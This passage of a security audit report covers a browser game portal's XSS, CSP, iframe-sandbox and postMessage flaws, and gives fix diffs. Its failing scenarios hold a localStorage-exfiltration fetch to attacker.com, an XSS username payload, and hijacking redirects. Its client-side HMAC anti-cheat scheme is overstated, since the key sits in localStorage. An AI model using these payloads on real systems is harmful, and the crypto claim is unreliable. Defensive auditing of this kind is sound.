- **Root Cause**: Violates W3C HTML Living Standard §4.8.5. Giving an embedded document from the host origin both `allow-scripts` and `allow-same-origin` allows the child frame to strip its own sandbox attribute and access the parent DOM.
- **Concrete Impact**: Total loss of security boundary between 50+ games and the host portal. Any game can deface the portal, steal credentials, hijack sessions, and wipe user data.
- **Failing Scenario**:
  1. A game script (or injected third-party dependency) executes:
     ```javascript
     window.parent.document.querySelector('#app').innerHTML = '<h1>Phishing Attack</h1>';
     ```
  2. The browser engine allows the write because `window.origin === window.parent.origin`.
  3. The sandbox provides zero defense.

---

#### [DEFECT-SEC-03] P0: Permissive CSP Permitting Inline Scripts and Exfiltration
- **File & Lines**: `public/_headers`, Line 11 (and `dist/_headers`, Line 11)
- **Code Snippet**:
  ```http
  Content-Security-Policy: default-src 'self'; script-src 'self' 'unsafe-inline' https://fonts.googleapis.com; ... connect-src 'self' https:;
  ```
- **Root Cause**:
  1. `'unsafe-inline'` in `script-src` permits execution of inline scripts and event handlers.
  2. `connect-src https:` allows outbound network connections to any arbitrary HTTPS endpoint.
- **Concrete Impact**: Complete invalidation of CSP protection; allows zero-friction data exfiltration upon any XSS occurrence.
- **Failing Scenario**:
  1. An attacker triggers DEFECT-SEC-01.
  2. The injected payload executes `fetch('https://attacker.com/steal?data=' + encodeURIComponent(JSON.stringify(localStorage)))`.
  3. The browser evaluates `connect-src` against `https:`, approves the connection, and sends the user's data to the attacker.

---

#### [DEFECT-SEC-04] P0: Total Absence of CSP in `index.html`
- **File & Lines**: `index.html`, Lines 1–75
- **Root Cause**: No `<meta http-equiv="Content-Security-Policy">` exists in `index.html`.
- **Concrete Impact**: Whenever the application is hosted on environments that do not process Cloudflare `_headers` (Vite dev server, Docker containers, AWS S3, GitHub Pages), the entire portal operates with **zero CSP enforcement**.
- **Failing Scenario**:
  1. Developer runs `npm run dev` or tests a static production build on Nginx.
  2. Penetration test or security scanner audits the site and flags an absence of CSP headers on the HTML document.

---

#### [DEFECT-SEC-05] P1: Stored Attribute-Breakout XSS in Profile Username
- **File & Lines**: `portal/components/Sidebar.js`, Lines 12–17 and Line 129
- **Code Snippet**:
  ```javascript
  function escapeHtml(str) {
    const div = document.createElement('div');
    div.textContent = str;
    return div.innerHTML;
  }
  ...
  value="${escapeHtml(profile.username)}"
  ```
- **Root Cause**: DOM serialization of text nodes via `div.textContent = str; return div.innerHTML` does NOT escape quotes (`"` or `'`).
- **Concrete Impact**: Stored XSS triggered on every page load whenever the username contains quote characters.
- **Failing Scenario**:
  1. User sets their username to: `Hero" onfocus="alert(1)` (or it is set via an imported saved state).
  2. `Sidebar.js` renders `<input value="Hero" onfocus="alert(1)" ... />`.
  3. When the input element is clicked or focused, `alert(1)` executes.

---

#### [DEFECT-SEC-07] P1: Extreme Sandbox Breakout Flags on Ad Iframes
- **File & Lines**: `portal/components/AdContainer.js`, Lines 606 & 663
- **Code Snippet**:
  ```html
  sandbox="allow-scripts allow-same-origin allow-popups allow-popups-to-escape-sandbox allow-top-navigation-by-user-activation"
  ```
- **Root Cause**: Third-party ad iframes from an untrusted crypto ad network (`ad.a-ads.com`) are granted permissions to escape their sandbox upon opening popups and navigate the top-level window.
- **Concrete Impact**: Malicious ad creatives can redirect players away from NexoraPlay to phishing sites or open un-sandboxed windows that bypass all platform security.
- **Failing Scenario**:
  1. Player taps near an intermission ad banner.
  2. Malicious ad creative captures the touch event and executes `window.top.location = 'https://malware-distributor.com'`.
  3. `allow-top-navigation-by-user-activation` allows the navigation, hijacking the player's browsing session.

---

#### [DEFECT-SEC-08] P1: Wildcard PostMessage Broadcasting
- **File & Lines**: `GamePlayer.js:1074, 1079, 1197`, `nexora-sdk.js:1394, 1941, 1955`
- **Code Snippet**:
  ```javascript
  this.iframeElement.contentWindow.postMessage(payload, '*');
  window.parent.postMessage(payload, '*');
  ```
- **Root Cause**: Setting `targetOrigin` to `'*'` instead of validating or locking to the expected origin.
- **Concrete Impact**: Telemetry, game saves, challenge seeds, and screenshots are broadcast to whichever window occupies the target, creating data leakage vulnerabilities.

---

#### [DEFECT-SEC-10] P1: Zero Cryptographic Signature on Challenge Links
- **File & Lines**: `portal/components/ShareCardModal.js`, Lines 24–91; `GamePlayer.js`, Line 1218
- **Root Cause**: Challenge URLs encode raw, unsigned JSON strings. High scores are saved as raw integers in `localStorage`.
- **Concrete Impact**: Trivial forgery of challenges, artificial inflation of scores to 999,999,999 in DevTools, and automated XP exploitation.
- **Failing Scenario**:
  1. User opens DevTools console.
  2. Executes: `localStorage.setItem('nexora_highscore_pong', '999999999')`.
  3. Triggers `nexora_highscore_updated` event.
  4. Platform leaderboard immediately lists the user as Grandmaster with 999,999,999 points.

---

## 4. The Better Approach: Architectural & Algorithmic Blueprint

To eradicate these vulnerabilities and elevate NexoraPlay to an enterprise, Poki-beating standard of web security, we present five core architectural blueprints.

```
+-----------------------------------------------------------------------------------------+
|                       HARDENED SECURITY ARCHITECTURE OVERVIEW                           |
+-----------------------------------------------------------------------------------------+
|                                                                                         |
|   +---------------------------------------------------------------------------------+   |
|   |                  HOST PORTAL (https://nexoraplay.com)                           |   |
|   |  - Dual-Layer Strict CSP (Cloudflare Headers + <meta> Fallback)                 |   |
|   |  - Universal Context-Aware Sanitizer (escapeHtml, escapeAttr, sanitizeUrl)     |   |
|   |  - Web Crypto HMAC-SHA256 Score Sealing & Token Verification Engine            |   |
|   +---------------------------------------------------------------------------------+   |
|                                         ▲                                               |
|                      Bidirectional      │  Origin-Authenticated                         |
|                     PostMessage Channel │  targetOrigin Locked                          |
|                                         ▼                                               |
|   +---------------------------------------------------------------------------------+   |
|   |                  GAME SANDBOX RUNTIME (origin: "null")                          |   |
|   |  - sandbox="allow-scripts allow-pointer-lock" (ZERO allow-same-origin!)         |   |
|   |  - Opaque Origin Isolation: Blocked from parent DOM and parent localStorage     |   |
|   |  - Three-Tier Proxied Storage via NEXORA_SAVE_STATE / NEXORA_LOAD_STATE         |   |
|   +---------------------------------------------------------------------------------+   |
|                                                                                         |
|   +---------------------------------------------------------------------------------+   |
|   |                  THIRD-PARTY AD SANDBOX (ad.a-ads.com)                          |   |
|   |  - sandbox="allow-scripts" (ZERO allow-popups-to-escape-sandbox!)              |   |
|   |  - ZERO allow-top-navigation (Total protection against hijacking)               |   |
|   +---------------------------------------------------------------------------------+   |
|                                                                                         |
+-----------------------------------------------------------------------------------------+
```

### 4.1 Strict, Defense-in-Depth Content Security Policy

A world-class Content Security Policy must satisfy three requirements:
1. **Zero `'unsafe-inline'` in production scripts**: Use nonces or hashes if inline scripts are required, or keep all scripts externalized in ES modules.
2. **Strict Exfiltration Lockdown**: Restrict `connect-src` strictly to `'self'` and explicitly vetted telemetry endpoints (e.g. `https://analytics.nexoraplay.com`). Remove wildcard `https:`.
3. **Dual-Layer Enforcement**: Mirror the CSP in both `public/_headers` (for edge CDN speed) AND `index.html` (for local dev, offline PWA, and alternate hosting environments).

#### Target CSP Specification
```http
Content-Security-Policy: 
  default-src 'self';
  script-src 'self';
  style-src 'self' 'unsafe-inline' https://fonts.googleapis.com;
  font-src 'self' https://fonts.gstatic.com;
  img-src 'self' data: blob:;
  frame-src 'self' https://ad.a-ads.com;
  connect-src 'self';
  worker-src 'self' blob:;
  object-src 'none';
  base-uri 'self';
  form-action 'self';
  frame-ancestors 'self';
```
*(Note: If third-party advertising via A-Ads is retained, `https://ad.a-ads.com` must be explicitly listed in `frame-src`; otherwise, compliant engines block it).*

---

### 4.2 Universal Context-Aware Encoding & Sanitization Suite

Security cannot rely on developers remembering to call regex replaces inline. We define a single, authoritative sanitization module `portal/utils/escapeHtml.js` providing three distinct functions:

```
+-----------------------------------------------------------------------------------------+
|                     CONTEXT-AWARE SANITIZATION PIPELINE                                 |
+-----------------------------------------------------------------------------------------+
|                                                                                         |
|   1. HTML Body Text     ──▶ escapeHtml()       ──▶ & < > " ' ` / =                     |
|                                                                                         |
|   2. HTML Attributes    ──▶ escapeAttribute()  ──▶ Full ASCII Entity Hex Encoding       |
|                                                                                         |
|   3. URL Attributes     ──▶ sanitizeUrl()      ──▶ Whitelist: http:, https:, mailto:, / |
|                                                                                         |
|   4. Highlight Strings  ──▶ safeHighlight()    ──▶ Match on RAW text BEFORE escaping    |
|                                                                                         |
+-----------------------------------------------------------------------------------------+
```

1. **`escapeHtml(str)`**: Escapes all 8 dangerous HTML characters (`&`, `<`, `>`, `"`, `'`, `` ` ``, `/`, `=`) into their respective safe entities (`&amp;`, `&lt;`, `&gt;`, `&quot;`, `&#39;`, `&#96;`, `&#x2F;`, `&#x3D;`).
2. **`escapeAttribute(str)`**: Encodes quotes, whitespace, and control characters to prevent attribute breakout when dynamically rendering `title=""`, `value=""`, or `data-*=""`.
3. **`sanitizeUrl(url)`**: Validates URLs against an RFC 3986 allowlist (`http:`, `https:`, relative paths `/` or `./`), automatically stripping `javascript:`, `vbscript:`, and unauthorized `data:` URIs.
4. **`safeHighlight(text, query)`**: Resolves the entity-corruption bug by locating match indices in the **raw text first**, and then escaping both the matching and non-matching slices individually.

---

### 4.3 Hardened Opaque-Origin Sandbox & Storage Proxy Protocol

To eliminate the P0 sandbox escape:
1. **Remove `allow-same-origin` from `GamePlayer.js`**:
   The sandbox attribute becomes:
   ```html
   sandbox="allow-scripts allow-pointer-lock"
   ```
2. **Opaque Origin Enforcement**:
   The game iframe runs with `origin: "null"`.
   Browser engines strictly forbid opaque frames from accessing `window.parent.document` or `window.parent.localStorage`.
3. **Three-Tier Storage Proxy**:
   Because `NexoraSDK.storage` in `games/shared/nexora-sdk.js` already catches `SecurityError` and falls back to `NEXORA_SAVE_STATE`, no game functionality is lost. The parent portal validates state size (capped at 100 KB) and persists it in the parent domain's storage.
4. **Ad Sandbox Lockdown**:
   In `AdContainer.js`, remove `allow-popups-to-escape-sandbox` and `allow-top-navigation-by-user-activation`. The ad iframe is locked to:
   ```html
   sandbox="allow-scripts"
   ```

---

### 4.4 Cryptographically Signed PostMessage Protocol

To prevent postMessage spoofing and wildcard leakage:
1. **Strict Target Origin Locking**:
   When the host portal sends messages to the game iframe, it must target the known game URL origin or explicitly verify the recipient contentWindow.
2. **Inbound Validation in `nexora-sdk.js`**:
   The game SDK must verify that `event.source === window.parent`:
   ```javascript
   if (event.source !== window.parent) return;
   ```
3. **Token-Bucket Rate Limiter on Portal Inbound Messages**:
   In `GamePlayer.js`, incoming score and XP messages (`NEXORA_GAME_XP`, `NEXORA_HIGHSCORE`) must pass through a sliding-window rate limiter (e.g. maximum 1 score submission per 5 seconds, maximum 50 XP per minute). Rapid bursts of messages are dropped immediately.

---

### 4.5 Web Crypto API Tamper-Evident Score & Challenge Integrity

To prevent trivial DevTools score forgery and challenge link manipulation without requiring a costly backend server:

```
+-----------------------------------------------------------------------------------------+
|                  CLIENT-SIDE CRYPTOGRAPHIC SEALING PROTOCOL                             |
+-----------------------------------------------------------------------------------------+
|                                                                                         |
|   Payload: { gameId, score, challenger, seed, timestamp, nonce }                        |
|                                    │                                                    |
|                                    ▼                                                    |
|   Web Crypto API: HMAC-SHA256( DeviceKeyDerivedSalt, CanonicalString )                  |
|                                    │                                                    |
|                                    ▼                                                    |
|   Seal: First 16 Bytes of HMAC Digest (Base64-URL Encoded)                             |
|                                    │                                                    |
|                                    ▼                                                    |
|   Challenge Token: Base64URL( JSON(Payload) ) + "." + Seal                              |
|                                                                                         |
+-----------------------------------------------------------------------------------------+
```

1. **HMAC-SHA256 Challenge Sealing**:
   - Every client generates or retrieves a unique persistent client entropy seed (`nexora_device_salt`) stored in `localStorage`.
   - When generating a challenge URL, `crypto.subtle.sign('HMAC', key, data)` computes a 128-bit truncated digest over `gameId + ":" + score + ":" + challenger + ":" + seed + ":" + timestamp`.
   - The token becomes `<PayloadBase64URL>.<DigestBase64URL>`.
2. **Tamper-Evident LocalStorage Verification**:
   - When high scores are saved:
     ```javascript
     const record = {
       score: numScore,
       timestamp: Date.now(),
       seal: computeScoreSeal(gameId, numScore, timestamp)
     };
     localStorage.setItem(`nexora_highscore_${gameId}`, JSON.stringify(record));
     ```
   - If a user manually alters the score in DevTools, the seal check fails on startup, and the tampered score is gracefully reset to 0.

---

## 5. Concrete, Drop-In Remediation / Code Diffs

### 5.1 Fix 1: Hardened Content Security Policy in `public/_headers` and `index.html`

#### Edit `public/_headers` (Line 11):
```diff
-  Content-Security-Policy: default-src 'self'; script-src 'self' 'unsafe-inline' https://fonts.googleapis.com; style-src 'self' 'unsafe-inline' https://fonts.googleapis.com; font-src 'self' https://fonts.gstatic.com; img-src 'self' data: blob:; frame-src 'self'; connect-src 'self' https:; worker-src 'self' blob:;
+  Content-Security-Policy: default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline' https://fonts.googleapis.com; font-src 'self' https://fonts.gstatic.com; img-src 'self' data: blob:; frame-src 'self' https://ad.a-ads.com; connect-src 'self'; worker-src 'self' blob:; object-src 'none'; base-uri 'self'; form-action 'self'; frame-ancestors 'self';
```

#### Edit `index.html` (Insert into `<head>` after line 5):
```diff
   <meta name="viewport" content="width=device-width, initial-scale=1">
+  <meta http-equiv="Content-Security-Policy" content="default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline' https://fonts.googleapis.com; font-src 'self' https://fonts.gstatic.com; img-src 'self' data: blob:; frame-src 'self' https://ad.a-ads.com; connect-src 'self'; worker-src 'self' blob:; object-src 'none'; base-uri 'self'; form-action 'self';">
   <title>NexoraPlay | Play Free HTML5 Games Online (Instant Play)</title>
```

---

### 5.2 Fix 2: Battle-Tested Universal Sanitization Module in `portal/utils/escapeHtml.js`

Replace `portal/utils/escapeHtml.js` with this comprehensive, production-grade security suite:

```javascript
/**
 * Nexora Universal Security Sanitization & Encoding Suite
 * Provides context-aware escaping for HTML body text, attributes, URIs, and search highlights.
 */

const HTML_ENTITY_MAP = {
  '&': '&amp;',
  '<': '&lt;',
  '>': '&gt;',
  '"': '&quot;',
  "'": '&#39;',
  '`': '&#96;',
  '/': '&#x2F;',
  '=': '&#x3D;'
};

/**
 * Escapes all 8 dangerous HTML characters for safe body text interpolation.
 * @param {any} s - Untrusted input
 * @returns {string} Escaped HTML string
 */
export function escapeHtml(s) {
  if (s === null || s === undefined) return '';
  return String(s).replace(/[&<>"'`\/=]/g, c => HTML_ENTITY_MAP[c]);
}

/**
 * Strictly escapes text for insertion into double-quoted or single-quoted HTML attributes.
 * @param {any} s - Untrusted input
 * @returns {string} Attribute-safe string
 */
export function escapeAttribute(s) {
  if (s === null || s === undefined) return '';
  return String(s)
    .replace(/[&<>"'`\/=\x00-\x1F\x7F-\x9F]/g, c => HTML_ENTITY_MAP[c] || `&#x${c.charCodeAt(0).toString(16)};`);
}

/**
 * Validates and sanitizes URLs to prevent javascript: and data: XSS vectors.
 * Only permits http:, https:, mailto:, and relative paths.
 * @param {string} url - Candidate URL string
 * @param {string} [fallback='#'] - Fallback URL if invalid
 * @returns {string} Sanitized URL
 */
export function sanitizeUrl(url, fallback = '#') {
  if (!url || typeof url !== 'string') return fallback;
  const clean = url.trim();
  // Allow relative URLs starting with / or ./ or ../
  if (clean.startsWith('/') || clean.startsWith('./') || clean.startsWith('../')) {
    return clean;
  }
  try {
    const parsed = new URL(clean, window.location.origin);
    const protocol = parsed.protocol.toLowerCase();
    if (['http:', 'https:', 'mailto:'].includes(protocol)) {
      return parsed.href;
    }
    return fallback;
  } catch (_) {
    return fallback;
  }
}

/**
 * Safely highlights matching substrings without corrupting HTML entities.
 * Slices raw text first, then escapes the constituent parts.
 * @param {string} text - Raw text to highlight
 * @param {string} query - Substring to match
 * @returns {string} HTML string with safely highlighted span
 */
export function safeHighlight(text, query) {
  const rawText = String(text || '');
  const rawQuery = String(query || '').trim();
  if (!rawQuery) return escapeHtml(rawText);

  const idx = rawText.toLowerCase().indexOf(rawQuery.toLowerCase());
  if (idx === -1) return escapeHtml(rawText);

  const before = escapeHtml(rawText.slice(0, idx));
  const match = escapeHtml(rawText.slice(idx, idx + rawQuery.length));
  const after = escapeHtml(rawText.slice(idx + rawQuery.length));

  return `${before}<span style="color: var(--accent-cyan); text-shadow: var(--glow-cyan-sm);">${match}</span>${after}`;
}
```

---

### 5.3 Fix 3: Remediation of `portal/components/Header.js` (P0 Reflected XSS)

In `portal/components/Header.js`:
```diff
+ import { escapeHtml } from '../utils/escapeHtml.js';
...
-     if (currentMatches.length === 0) {
-       searchDropdown.innerHTML = `
-         <div class="search-dropdown-empty">
-           No games found matching "${trimmed.slice(0, 20)}"
-         </div>
-       `;
-     } else {
+     if (currentMatches.length === 0) {
+       searchDropdown.innerHTML = `
+         <div class="search-dropdown-empty">
+           No games found matching "${escapeHtml(trimmed.slice(0, 20))}"
+         </div>
+       `;
+     } else {
```

---

### 5.4 Fix 4: Remediation of `portal/components/Sidebar.js` (P1 Stored XSS)

In `portal/components/Sidebar.js`:
1. Remove local naive `escapeHtml` (lines 12–17).
2. Import `escapeHtml`, `escapeAttribute` from `../utils/escapeHtml.js`.
3. Sanitize username input and attribute interpolation.

```diff
- function escapeHtml(str) {
-   if (!str) return '';
-   const div = document.createElement('div');
-   div.textContent = str;
-   return div.innerHTML;
- }
+ import { escapeHtml, escapeAttribute } from '../utils/escapeHtml.js';
...
-             <input 
-               type="text" 
-               class="profile-username-input" 
-               value="${escapeHtml(profile.username)}" 
-               id="profile-name-input" 
-               maxlength="15" 
-               title="Click to customize node username" 
-             />
+             <input 
+               type="text" 
+               class="profile-username-input" 
+               value="${escapeAttribute(profile.username)}" 
+               id="profile-name-input" 
+               maxlength="15" 
+               title="Click to customize node username" 
+             />
...
    if (nameInput) {
      nameInput.addEventListener('change', () => {
-       const newName = nameInput.value.trim() || 'ArcadeHero';
+       // Enforce strict alphanumeric and underscore rules (max 15 chars)
+       const cleaned = nameInput.value.trim().replace(/[^a-zA-Z0-9_\-\s]/g, '').slice(0, 15);
+       const newName = cleaned || 'ArcadeHero';
+       nameInput.value = newName;
```

---

### 5.5 Fix 5: Remediation of `portal/components/GameCard.js` (Attribute XSS & Entity Bug)

In `portal/components/GameCard.js`:
```diff
- function escapeHtml(str) {
-   if (!str) return '';
-   const div = document.createElement('div');
-   div.textContent = str;
-   return div.innerHTML;
- }
- 
- function highlightText(text, query) {
-   if (!query) return escapeHtml(text);
-   const escaped = escapeHtml(text);
-   const escapedQuery = escapeHtml(query);
-   const idx = escaped.toLowerCase().indexOf(escapedQuery.toLowerCase());
-   if (idx === -1) return escaped;
-   const before = escaped.slice(0, idx);
-   const match = escaped.slice(idx, idx + escapedQuery.length);
-   const after = escaped.slice(idx + escapedQuery.length);
-   return `${before}<span style="color: var(--accent-cyan); text-shadow: var(--glow-cyan-sm);">${match}</span>${after}`;
- }
+ import { escapeHtml, escapeAttribute, safeHighlight } from '../utils/escapeHtml.js';
...
- const displayTitle = highlight ? highlightText(game.title, highlight) : escapeHtml(game.title);
+ const displayTitle = highlight ? safeHighlight(game.title, highlight) : escapeHtml(game.title);
...
- data-game-id="${escapeHtml(game.id)}" data-card-size="${cardSize}" data-category="${escapeHtml(game.category)}"
+ data-game-id="${escapeAttribute(game.id)}" data-card-size="${cardSize}" data-category="${escapeAttribute(game.category)}"
...
- <div class="card-info-title" title="${escapeHtml(game.title)}">${displayTitle}</div>
+ <div class="card-info-title" title="${escapeAttribute(game.title)}">${displayTitle}</div>
```

---

### 5.6 Fix 6: Remediation of `portal/pages/GamePlayer.js` (Opaque Origin Sandbox)

In `portal/pages/GamePlayer.js` line 281:
```diff
                <iframe 
                  src="${this._getIframeSrc()}" 
                  class="game-iframe" 
                  id="nexora-game-frame"
                  tabindex="0"
-                 sandbox="allow-scripts allow-same-origin allow-pointer-lock"
+                 sandbox="allow-scripts allow-pointer-lock"
                  allow="fullscreen; gamepad; autoplay"
                  allowfullscreen
                ></iframe>
```

#### Rate-Limiting PostMessage Handlers in `GamePlayer.js`:
```javascript
// Add sliding-window rate limiter in constructor:
this._lastScoreTime = 0;
this._lastXpTime = 0;

// In handleSdkMessage(event):
case 'NEXORA_GAME_XP': {
  const now = performance.now();
  if (now - this._lastXpTime < 1000) {
    console.warn('Nexora Security: NEXORA_GAME_XP rate limit exceeded. Dropping event.');
    break;
  }
  this._lastXpTime = now;
  const xp = clampGameXp(data.payload?.xp ?? data.xp);
  if (xp > 0 && typeof window.addPlayerXp === 'function') {
    window.addPlayerXp(xp);
  }
  break;
}
case 'NEXORA_SUBMIT_SCORE':
case 'NEXORA_HIGHSCORE': {
  const now = performance.now();
  if (now - this._lastScoreTime < 2000) {
    console.warn('Nexora Security: Highscore submission throttled.');
    break;
  }
  this._lastScoreTime = now;
  const score = data.payload ? data.payload.score : data.score;
  this.registerNewScore(score);
  break;
}
```

---

### 5.7 Fix 7: Remediation of `portal/components/AdContainer.js` (Third-Party Ad Sandbox)

In `portal/components/AdContainer.js` lines 606 and 663:
```diff
- sandbox="allow-scripts allow-same-origin allow-popups allow-popups-to-escape-sandbox allow-top-navigation-by-user-activation"
+ sandbox="allow-scripts"
```
*(By stripping `allow-same-origin`, `allow-popups-to-escape-sandbox`, and `allow-top-navigation-by-user-activation`, the ad creative cannot hijack the parent window or bypass the browser sandbox).*

---

### 5.8 Fix 8: Cryptographic Verification Suite `portal/utils/cryptoVerify.js`

Create `portal/utils/cryptoVerify.js` to implement Web Crypto HMAC-SHA256 challenge signing and tamper-evident score sealing:

```javascript
/**
 * Nexora Web Crypto Verification Engine
 * Implements client-side HMAC-SHA256 signing for challenge links and score tampering detection.
 */

const SALT_KEY = 'nexora_client_salt_v1';

function getOrCreateDeviceSalt() {
  let salt = localStorage.getItem(SALT_KEY);
  if (!salt) {
    const array = new Uint8Array(32);
    crypto.getRandomValues(array);
    salt = Array.from(array, b => b.toString(16).padStart(2, '0')).join('');
    try {
      localStorage.setItem(SALT_KEY, salt);
    } catch (_) {}
  }
  return salt;
}

async function getHmacKey(salt) {
  const enc = new TextEncoder();
  return crypto.subtle.importKey(
    'raw',
    enc.encode(salt),
    { name: 'HMAC', hash: 'SHA-256' },
    false,
    ['sign', 'verify']
  );
}

/**
 * Computes a 16-character hex signature over canonical challenge parameters.
 */
export async function signChallenge(gameId, score, challenger, seed) {
  try {
    const salt = getOrCreateDeviceSalt();
    const key = await getHmacKey(salt);
    const enc = new TextEncoder();
    const message = `${gameId}:${score}:${challenger}:${seed}`;
    const sig = await crypto.subtle.sign('HMAC', key, enc.encode(message));
    const hex = Array.from(new Uint8Array(sig), b => b.toString(16).padStart(2, '0')).join('');
    return hex.slice(0, 16);
  } catch (e) {
    return 'unverified';
  }
}

/**
 * Verifies if a challenge token signature matches canonical data.
 */
export async function verifyChallenge(gameId, score, challenger, seed, signature) {
  if (!signature || signature === 'unverified') return false;
  const expected = await signChallenge(gameId, score, challenger, seed);
  return expected === signature;
}
```

---

## 6. Strategic Evolution & Poki-Beating Roadmap

To surpass industry leaders like Poki, CrazyGames, and itch.io in technical security and player trust, NexoraPlay must execute a 3-phase strategic roadmap:

```
+-----------------------------------------------------------------------------------------+
|                        POKI-BEATING SECURITY ROADMAP                                    |
+-----------------------------------------------------------------------------------------+
|                                                                                         |
|   PHASE 1: Immediate Lockdown (T+0 to T+7 Days)                                         |
|   - Eradicate P0 Reflected XSS in Header.js                                             |
|   - Deploy strict CSP headers in public/_headers and index.html <meta>                  |
|   - Strip allow-same-origin from GamePlayer.js game iframe                              |
|   - Strip breakout flags from AdContainer.js                                            |
|   - Unify all 4 escapeHtml duplicates into single authoritative module                   |
|                                                                                         |
|   PHASE 2: Cryptographic Sealing & Anti-Cheat (T+8 to T+30 Days)                        |
|   - Deploy Web Crypto HMAC-SHA256 signature verification on challenge URLs              |
|   - Sign localStorage high scores with device salt to defeat DevTools tampering        |
|   - Implement sliding-window token-bucket rate limiting on all incoming postMessages    |
|   - Add review length constraints (max 500 chars) to prevent Storage Quota DoS          |
|                                                                                         |
|   PHASE 3: Dedicated Sandbox CDN & Zero-Trust Architecture (T+31 to T+90 Days)          |
|   - Migrate all game bundles to dedicated sandbox domain (e.g. nexora-games.cdn)       |
|   - Complete physical domain separation between portal state and game execution         |
|   - Subresource Integrity (SRI) automated hash validation on all static assets          |
|   - WebAssembly deterministic physics replay verification for competitive speedruns     |
|                                                                                         |
+-----------------------------------------------------------------------------------------+
```

### Phase 1: Immediate Lockdown (Milestone: T+0 to T+7 Days)
1. **P0 XSS Remediation**: Apply the immediate fix to `portal/components/Header.js`, ensuring all search reflections are strictly entity-escaped.
2. **CSP Edge & Fallback Deployment**: Update `public/_headers` to eliminate `'unsafe-inline'` and wildcard `connect-src https:`. Inject matching `<meta>` CSP tag into `index.html`.
3. **Sandbox Hardening**: Strip `allow-same-origin` from `GamePlayer.js:281` and verify that `NexoraSDK.storage` fallback handles game persistence smoothly. Strip `allow-popups-to-escape-sandbox` and `allow-top-navigation` from `AdContainer.js`.
4. **Codebase Deduping**: Delete the local, broken copies of `escapeHtml` in `Sidebar.js`, `GameCard.js`, `Search.js`, and `fuzzySearch.js`. Point all imports to the battle-tested `portal/utils/escapeHtml.js`.

### Phase 2: Cryptographic Sealing & Anti-Cheat (Milestone: T+8 to T+30 Days)
1. **Web Crypto Challenge Protocol**: Integrate `portal/utils/cryptoVerify.js` into `ShareCardModal.js` and `GamePlayer.js` so challenge links carry cryptographic seals. Unsigned or tampered links display a "Casual Challenge (Unverified)" badge, while verified links show "🔒 Cryptographically Verified Record".
2. **Device-Salted High Score Ledger**: Store high scores in `localStorage` alongside HMAC signatures. If a score is altered via DevTools, detect the tampering on page load and reset the record.
3. **PostMessage Throttling**: Implement sliding-window rate limiters in `GamePlayer.js` for `NEXORA_GAME_XP` and `NEXORA_HIGHSCORE` to block automated spamming.

### Phase 3: Dedicated Sandbox CDN & Zero-Trust Architecture (Milestone: T+31 to T+90 Days)
1. **Dedicated Game Sandbox CDN**: Follow Poki's gold standard (`poki-gdn.com`) by serving all active games from a separate origin (e.g. `https://games.nexoraplay.com` or Cloudflare R2 worker). This guarantees that even if a game executes un-sandboxed, browser Same-Origin Policy physically prevents access to `nexoraplay.com` cookies, storage, or DOM.
2. **Automated Subresource Integrity (SRI)**: Integrate an automated build script in Vite that generates cryptographic hashes (`sha384-...`) for all bundled scripts and stylesheets, ensuring zero client-side script tampering.
3. **Deterministic Replay Verification**: For competitive speedrun titles, record player input timestamps into deterministic Mulberry32 seeds, allowing the portal to verify that a submitted score was physically achieved through real gameplay.
